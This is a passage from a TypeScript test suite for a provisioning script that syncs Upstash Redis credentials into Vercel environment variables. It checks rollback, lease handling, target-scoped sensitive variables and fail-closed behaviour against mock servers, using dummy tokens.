                    /Withhold deployment until UPSTASH_REDIS_REST_URL and UPSTASH_REDIS_REST_TOKEN are verified together/
                  )
                  const afterSensRollback = JSON.parse(readFileSync(pairedStateFile, 'utf8')) as {
                    envs: Array<{ key: string; value?: string; updatedAt?: number }>
                  }
                  const postRollbackUrlRev =
                    afterSensRollback.envs.find((e) => e.key === 'UPSTASH_REDIS_REST_URL')?.updatedAt ?? 0

                  // Stale binding revision from before the earlier update is refused before any mutation
                  await assert.rejects(
                    runPairedProvAsync(
                      process.execPath,
                      ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                      {
                        cwd: pairedSyncDir,
                        encoding: 'utf8',
                        env: {
                          ...cleanPairedEnv,
                          UPSTASH_PREVIOUS_REDIS_REST_URL: distinctNonProdUrl,
                          UPSTASH_PREVIOUS_REDIS_REST_TOKEN: 'distinct_nonprod_tok',
                          UPSTASH_PREVIOUS_BINDING_REVISION: 'env_legacy_sens_u@401|env_legacy_sens_t@402',
                        },
                      }
                    ),
                    /matching current binding revision/
                  )

                  await runPairedProvAsync(
                    process.execPath,
                    ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                    {
                      cwd: pairedSyncDir,
                      encoding: 'utf8',
                      env: {
                        ...cleanPairedEnv,
                        UPSTASH_PREVIOUS_REDIS_REST_URL: distinctNonProdUrl,
                        UPSTASH_PREVIOUS_REDIS_REST_TOKEN: 'distinct_nonprod_tok',
                        UPSTASH_PREVIOUS_BINDING_REVISION: `env_legacy_sens_u@${postRollbackUrlRev}|env_legacy_sens_t@402`,
                      },
                    }
                  )
                  const afterSensMig = JSON.parse(readFileSync(pairedStateFile, 'utf8')) as {
                    envs: Array<{ key: string; type: string; value?: string; target: string[] }>
                  }
                  const migProdUrl = afterSensMig.envs.find(
                    (e) => e.key === 'UPSTASH_REDIS_REST_URL' && e.target.includes('production')
                  )
                  assert.equal(migProdUrl?.type, 'sensitive', 'legacy sensitive UPSTASH_REDIS_REST_URL must update in-place without destructive delete-before-create conversion')
                  assert.equal(migProdUrl?.value, pairedUpstashUrl)
                  assert.equal(
                    afterSensMig.envs.some((e) => e.key === 'EGGY_BACKOFFICE_UPSTASH_SYNC_LEASE'),
                    false,
                    'Vercel destination coordination lease must be released cleanly in finally'
                  )

                  writeFileSync(
                    join(pairedSyncDir, '.env'),
                    `UPSTASH_REDIS_REST_URL=${distinctNonProdUrl}\nUPSTASH_REDIS_REST_TOKEN=distinct_nonprod_tok\n`,
                    'utf8'
                  )

                  // Target-scoped sensitive recovery pairs: generic UPSTASH_PREVIOUS_REDIS_REST_* is rejected when distinct Production + Preview stores exist,
                  // target-scoped UPSTASH_PREVIOUS_PRODUCTION_* + UPSTASH_PREVIOUS_PREVIEW_* writes sensitive Preview URL even when it equals Production's previous URL,
                  // and expired leaked Vercel lease returning HTTP 403 duplicate is reaped while HTTP 403 permission error fails closed immediately.
                  writeFileSync(
                    pairedStateFile,
                    JSON.stringify({
                      envs: [
                        { id: 'env_leaked_lease', key: 'EGGY_BACKOFFICE_UPSTASH_SYNC_LEASE', type: 'plain', value: 'leaked:1000', target: ['production'], updatedAt: 440 },
                        { id: 'env_sens_prod_u', key: 'UPSTASH_REDIS_REST_URL', type: 'sensitive', value: distinctNonProdUrl, target: ['production'], updatedAt: 441 },
                        { id: 'env_sens_prod_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['production'], updatedAt: 442 },
                        { id: 'env_sens_prev_u', key: 'UPSTASH_REDIS_REST_URL', type: 'sensitive', value: 'https://stale-preview-c.upstash.io', target: ['preview', 'development'], updatedAt: 443 },
                        { id: 'env_sens_prev_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['preview', 'development'], updatedAt: 444 },
                      ],
                    }),
                    'utf8'
                  )
                  await assert.rejects(
                    runPairedProvAsync(
                      process.execPath,
                      ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--no-bootstrap-owner', '--json'],
                      {
                        cwd: pairedSyncDir,
                        encoding: 'utf8',
                        env: {
                          ...cleanPairedEnv,
                          UPSTASH_PREVIOUS_REDIS_REST_URL: distinctNonProdUrl,
                          UPSTASH_PREVIOUS_REDIS_REST_TOKEN: 'distinct_nonprod_tok',
                        },
                      }
                    ),
                    /UPSTASH_PREVIOUS_PRODUCTION_REDIS_REST_URL/
                  )
                  await assert.rejects(
                    runPairedProvAsync(
                      process.execPath,
                      ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                      {
                        cwd: pairedSyncDir,
                        encoding: 'utf8',
                        env: {
                          ...cleanPairedEnv,
                          UPSTASH_PREVIOUS_PRODUCTION_REDIS_REST_URL: distinctNonProdUrl,
                          UPSTASH_PREVIOUS_PRODUCTION_REDIS_REST_TOKEN: 'distinct_nonprod_tok',
                          UPSTASH_PREVIOUS_PRODUCTION_BINDING_REVISION: 'env_sens_prod_u@441|env_sens_prod_t@442',
                          UPSTASH_PREVIOUS_PREVIEW_REDIS_REST_URL: pairedUpstashUrl,
                          UPSTASH_PREVIOUS_PREVIEW_REDIS_REST_TOKEN: 'paired_tok',
                          UPSTASH_PREVIOUS_PREVIEW_BINDING_REVISION: 'env_sens_prev_u@443|env_sens_prev_t@444',
                          TEST_PERM_403: '1',
                        },
                      }
                    ),
                    /Unable to acquire Vercel destination coordination lease.*HTTP 403/
                  )
                  await runPairedProvAsync(
                    process.execPath,
                    ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                    {
                      cwd: pairedSyncDir,
                      encoding: 'utf8',
                      env: {
                        ...cleanPairedEnv,
                        UPSTASH_PREVIOUS_PRODUCTION_REDIS_REST_URL: distinctNonProdUrl,
                        UPSTASH_PREVIOUS_PRODUCTION_REDIS_REST_TOKEN: 'distinct_nonprod_tok',
                        UPSTASH_PREVIOUS_PRODUCTION_BINDING_REVISION: 'env_sens_prod_u@441|env_sens_prod_t@442',
                        UPSTASH_PREVIOUS_PREVIEW_REDIS_REST_URL: pairedUpstashUrl,
                        UPSTASH_PREVIOUS_PREVIEW_REDIS_REST_TOKEN: 'paired_tok',
                        UPSTASH_PREVIOUS_PREVIEW_BINDING_REVISION: 'env_sens_prev_u@443|env_sens_prev_t@444',
                        TEST_DUP_403: '1',
                      },
                    }
                  )
                  const afterScopedSens = JSON.parse(readFileSync(pairedStateFile, 'utf8')) as {
                    envs: Array<{ id: string; key: string; value?: string; target: string[] }>
                  }
                  assert.equal(
                    afterScopedSens.envs.find((e) => e.id === 'env_sens_prod_u')?.value,
                    pairedUpstashUrl
                  )
                  assert.equal(
                    afterScopedSens.envs.find((e) => e.id === 'env_sens_prev_u')?.value,
                    distinctNonProdUrl,
                    'sensitive Preview URL must always be written even when requested URL matches Production previous URL'
                  )

                  // Shared rescoped URL + existing Production token: when replacement token PATCH is rejected, replacement URL is deleted AND rescoped targets are restored
                  writeFileSync(
                    pairedStateFile,
                    JSON.stringify({
                      envs: [
                        { id: 'env_shared_rescope_u', key: 'UPSTASH_REDIS_REST_URL', type: 'plain', value: distinctNonProdUrl, target: ['production', 'preview', 'development'], updatedAt: 451 },
                        { id: 'env_prev_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['preview', 'development'], updatedAt: 452 },
                        { id: 'env_prod_only_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['production'], updatedAt: 453 },
                      ],
                    }),
                    'utf8'
                  )
                  await assert.rejects(
                    runPairedProvAsync(
                      process.execPath,
                      ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                      {
                        cwd: pairedSyncDir,
                        encoding: 'utf8',
                        env: {
                          ...cleanPairedEnv,
                          TEST_PLAIN_REJECT_TOK: '1',
                        },
                      }
                    ),
                    /Rolled back newly written UPSTASH_REDIS_REST_URL\. Restored rescoped target bindings\./
                  )
                  const afterSharedRescopeRollback = JSON.parse(readFileSync(pairedStateFile, 'utf8')) as {
                    envs: Array<{ id: string; target: string[] }>
                  }
                  assert.deepEqual(
                    afterSharedRescopeRollback.envs.find((e) => e.id === 'env_shared_rescope_u')?.target,
                    ['production', 'preview', 'development'],
                    'rescoped shared URL binding must be restored to include production when replacement pair fails'
                  )

                  // Indeterminate 2nd rescope (token rescope 502 without committing) inspects bindings under leases, restores completed URL rescope, and warns to withhold deployment
                  writeFileSync(
                    pairedStateFile,
                    JSON.stringify({
                      envs: [
                        { id: 'env_all_u', key: 'UPSTASH_REDIS_REST_URL', type: 'plain', value: 'https://legacy-all.upstash.io', target: ['production', 'preview', 'development'], updatedAt: 501 },
                        { id: 'env_all_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['production', 'preview', 'development'], updatedAt: 502 },
                      ],
                    }),
                    'utf8'
                  )
                  await assert.rejects(
                    runPairedProvAsync(
                      process.execPath,
                      ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                      {
                        cwd: pairedSyncDir,
                        encoding: 'utf8',
                        env: {
                          ...cleanPairedEnv,
                          TEST_INDET_RESCOPE_TOK: '1',
                        },
                      }
                    ),
                    /Restored rescoped target bindings\..*Withhold deployment/
                  )
                  const afterIndetRescope = JSON.parse(readFileSync(pairedStateFile, 'utf8')) as {
                    envs: Array<{ id: string; target: string[] }>
                  }
                  assert.deepEqual(
                    afterIndetRescope.envs.find((e) => e.id === 'env_all_u')?.target,
                    ['production', 'preview', 'development'],
                    'indeterminate token rescope must restore completed URL rescope so Production keeps its existing URL'
                  )

                  // Split-source token + URL (token in .env.local without URL while .env provides URL) fails closed before sending bearer token
                  writeFileSync(join(pairedSyncDir, '.env.local'), 'UPSTASH_REDIS_REST_TOKEN=split_tok_only\n', 'utf8')
                  await assert.rejects(
                    runPairedProvAsync(
                      process.execPath,
                      ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                      { cwd: pairedSyncDir, encoding: 'utf8', env: cleanPairedEnv }
                    ),
                    /Incomplete Upstash Redis credential pair/
                  )
                  rmSync(join(pairedSyncDir, '.env.local'), { force: true })

                  writeFileSync(
                    pairedStateFile,
                    JSON.stringify({
                      envs: [
                        { id: 'env_all_u', key: 'UPSTASH_REDIS_REST_URL', type: 'plain', value: 'https://legacy-all.upstash.io', target: ['production', 'preview', 'development'], updatedAt: 501 },
                        { id: 'env_all_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['production', 'preview', 'development'], updatedAt: 502 },
                      ],
                    }),
                    'utf8'
                  )
                  await runPairedProvAsync(
                    process.execPath,
                    ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                    { cwd: pairedSyncDir, encoding: 'utf8', env: cleanPairedEnv }
                  )
                  const afterRescope = JSON.parse(readFileSync(pairedStateFile, 'utf8')) as {
                    envs: Array<{ key: string; value?: string; target: string[] }>
                  }
                  assert.equal(
                    afterRescope.envs.find(
                      (e) => e.key === 'UPSTASH_REDIS_REST_URL' && e.target.length === 1 && e.target[0] === 'production'
                    )?.value,
                    pairedUpstashUrl
                  )
                  assert.equal(
                    afterRescope.envs.find(
                      (e) => e.key === 'UPSTASH_REDIS_REST_URL' && e.target.includes('preview') && !e.target.includes('production')
                    )?.value,
                    distinctNonProdUrl
                  )
                } finally {
                  await new Promise<void>((r) => distinctNonProdMockUpstash.close(() => r()))
                }
              } finally {
                await new Promise<void>((resolveClose) => pairedMockUpstash.close(() => resolveClose()))
                rmSync(pairedSyncDir, { recursive: true, force: true })
              }
            } finally {
              rmSync(splitDir, { recursive: true, force: true })
            }
          } finally {
            rmSync(provReconcileDir, { recursive: true, force: true })
          }
        } finally {
          if (prevStoreEnv === undefined) delete process.env.BACKOFFICE_STAFF_STORE_PATH
          else process.env.BACKOFFICE_STAFF_STORE_PATH = prevStoreEnv
          if (prevOwnerEmail === undefined) delete process.env.BACKOFFICE_OWNER_EMAIL
          else process.env.BACKOFFICE_OWNER_EMAIL = prevOwnerEmail
          if (prevOwnerHash === undefined) delete process.env.BACKOFFICE_OWNER_PASSWORD_HASH
          else process.env.BACKOFFICE_OWNER_PASSWORD_HASH = prevOwnerHash
          if (prevFailWa === undefined) delete process.env.TEST_FAIL_WEBAUTHN_RENAME
          else process.env.TEST_FAIL_WEBAUTHN_RENAME = prevFailWa
        }
      } finally {
        rmSync(sessDir, { recursive: true, force: true })
      }
    } finally {
      rmSync(bootDir, { recursive: true, force: true })
    }
  } finally {
    rmSync(noNodeBinDir, { recursive: true, force: true })
    rmSync(repoDir, { recursive: true, force: true })
  }
})
